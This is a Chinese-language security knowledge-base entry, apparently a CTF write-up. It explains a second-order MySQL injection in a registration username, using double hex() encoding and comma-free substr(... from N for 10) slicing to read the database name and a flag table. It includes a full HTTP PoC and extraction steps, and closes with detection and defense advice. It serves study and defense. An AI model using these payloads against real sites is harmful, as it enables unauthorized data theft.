---
id: web-generic-sqli-register-username-numeric-expression-double-hex-substr-from-for
title: 注册用户名数值表达式注入 0'+(select ...)+'0：MySQL 求值后作为用户名回显，hex(hex()) 保纯数字 + substr(... from N for 10) 规避 DOUBLE 科学计数法丢精度
type: scenario
domain: web
path: web/generic/sqli
technique: register-username-numeric-expression-injection-double-hex-from-for
tags:
- sqli
- mysql
- second-order
- register
- username
- hex
- substr
- from-for
- precision
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1439
  verified_at: '2026-12-20T20:11:06+08:00'
  notes: 已对照原文与截图核对：注册 payload、两次 hex、substr from for、302/200 侧信道一致；hex 示例已改用中性串避免出现 flag 前缀
url: /docs/web/generic/sqli/web-generic-sqli-register-username-numeric-expression-double-hex-substr-from-for/
draft: false
kb_aliases:
- 0'+(select ...)+'0
- 用户名二次注入 hex(hex())
- 两次 hex 注入
- register username expression injection
- substr from for 绕逗号
- hex(hex(database()))
- 科学计数法精度 注入
- 数值表达式注入 用户名
---

## 一句话结论

注册时用户名被拼进 SQL 字符串字面量：提交 `username=0'+(select hex(hex(database())))+'0`，闭合外层单引号后该处变成数值表达式 `'0'+(子查询)+'0'`，MySQL 求值的结果（如 `373736353632`）被当作用户名落库；登录后个人页显示这串数字，两次 hex 解码即得库名。要读含字母的数据必须用 `hex(hex(...))` 保证输出只含数字；数字串过长会变成科学计数法丢精度，需 `substr(... from N for 10)` 分片。

## 原理

- **注入点与回显**：注册表单有 email / username / password；角色在登录后由 index.php 顶部的 `<span class="user-name">` 回显（原文由「用户名在登录后显示」判断用户名处存在二次注入）。payload 为 `0'+(select hex(hex(database())))+'0'`（表单里 `+` 要写成 `%2B`）。
- **表达式求值**：在 `'$username'` 的单引号上下文里，payload 把字面量闭合为 `'0'+(select ...)+'0'`。MySQL 中 `+` 是数值加法：`'0'` 转成数字 0，子查询结果转成数字后参与相加，整个表达式得到一个数值；落库后用户名即为该数值串。原文注册该 payload 成功（302 跳转 login.php），登录后 index.php 用户名处显示 `373736353632`，`"373736353632".decode('hex').decode('hex')` 得到 `web`（库名）。
- **为什么两次 hex**：含字母的字符串 `hex()` 后结果含 `a-f` 字母（如 `select hex('az')` = `617A`），与 `'0'` 相加时 MySQL 在字母处截断（`select '0'+hex('az')` → `617`）；`hex(hex(x))` 把每个字符再转成 ASCII 十六进制编码（只含 0-9），所以结果一定是纯数字串，可以完整参与数值运算。原文用两张 MySQL 截图（`select '0'+hex('test')` → `74657374`；`select '0'+hex(含字母的串)` → 只保留字母前的数字）演示。
- **精度问题**：数字串太长时 `'0'+...` 的结果是 DOUBLE，超过约 15~17 位有效数字就显示为科学计数法并丢位（原文示例：`select '0'+hex(hex('flag'))` → `3.636364336313637e15`，且 `hex(hex('fla'))` 已到 12 位）。所以每次用 `substr(hex(hex(目标)) from N for 10)` 只取 10 位。
- **逗号**：`substr(x, N, 10)` 的逗号在该环境会出错（/被拦），改用 SQL 标准的 `substr(x from N for 10)` 写法。
- **状态码侧信道**：原文提到「注册成功得到 302 跳转 login.php，注册失败只返回 200」——也可用于判断注入语句是否成功执行。
- 说明：原文没有贴后端源码，以上是按其描述与回显/截图还原的链路：用户名在注册时进入 SQL 单引号字面量并在 MySQL 侧被求值，随后作为用户名显示。

## 触发条件

- 可自助注册，且用户名被动态拼接进 SQL 的单引号字面量（非参数化）；
- 注册后该用户名能被回显（登录后的个人页等）；
- MySQL 对 `'0'+字符串` 的数值转换行为可用（非严格模式/普通 SELECT 均可）；
- 有 302/200 之类可区分的响应时，还可作为语句执行成败的侧信道。

## 利用步骤

1. 注册普通账号并登录，确认 index.php 顶部会回显用户名。
2. 把注册请求的 username 换成 `0'+(select hex(hex(database())))+'0'`（`+` 用 `%2B`），email/password 用新值。
3. 登录后在用户名处看到 `373736353632`；hex 解码两次得到库名 `web`。
4. 分片读 flag 表：`username=0'+(select substr(hex(hex((select * from flag))) from 1 for 10))+'0`，把 `from 1` 依次换成 `from 11`、`from 21`…，重复注册登录收集每段 10 位数字，拼接后 hex 解码两次即得 flag。
5. 若想确认语句是否成功，可参考注册成功 302 / 失败 200 的状态码差异。

## PoC

```http
POST /register.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=test@666.com&username=0'%2B(select hex(hex(database())))%2B'0&password=test

# 响应 302 → login.php；登录后 index.php 回显：
<span class="user-name">373736353632</span>
>>> "373736353632".decode('hex').decode('hex')
'web'

# 分片取 flag（每片 10 位）
username=0'%2B(select substr(hex(hex((select * from flag))) from 1 for 10))%2B'0
```

## 变体与关联

- 若回显的是数值列（如 id），同样可用 `'0'+(expr)+'0` 植入任意数值表达式；注意 `%2B` 编码 `+`。
- 免逗号写法 `substr(... from N for M)` / `mid(... from N for M)` 的更多用法：[[web-generic-sqli-in-numeric-exp710-from-for-ascii-bypass]]、[[web-generic-sqli-login-quote-escape-tab-substr-from-for-ascii-blind]]。
- 二次注入总览与同类案例：[[web-generic-sqli-second-order-injection]]、[[web-generic-sqli-session-username-db-value-second-order-or-one]]。
- 两次 hex 的另一种用途（把任意字符串变成纯数字串以绕数值转换截断）可与 `hex()` 单次结果对比理解。

## 检测与防御

- 注册/登录/所有读写一律使用参数化查询；不要把数据库里的 username 再拼进任何 SQL（INSERT/UPDATE/SELECT）。
- 用户名做格式白名单（如 `^[A-Za-z0-9_]{3,20}$`），拒绝引号、括号、`+`、`select`、`hex(` 等片段。
- 审计关注：注册请求里的 username 含 `'`、`+`、`(`、`select`、`hex(hex(`；数据库里用户名是纯数字串而邮箱/口令对应不上等异常。
- 响应统一化（不要用 302/200 暴露内部 SQL 执行结果）。
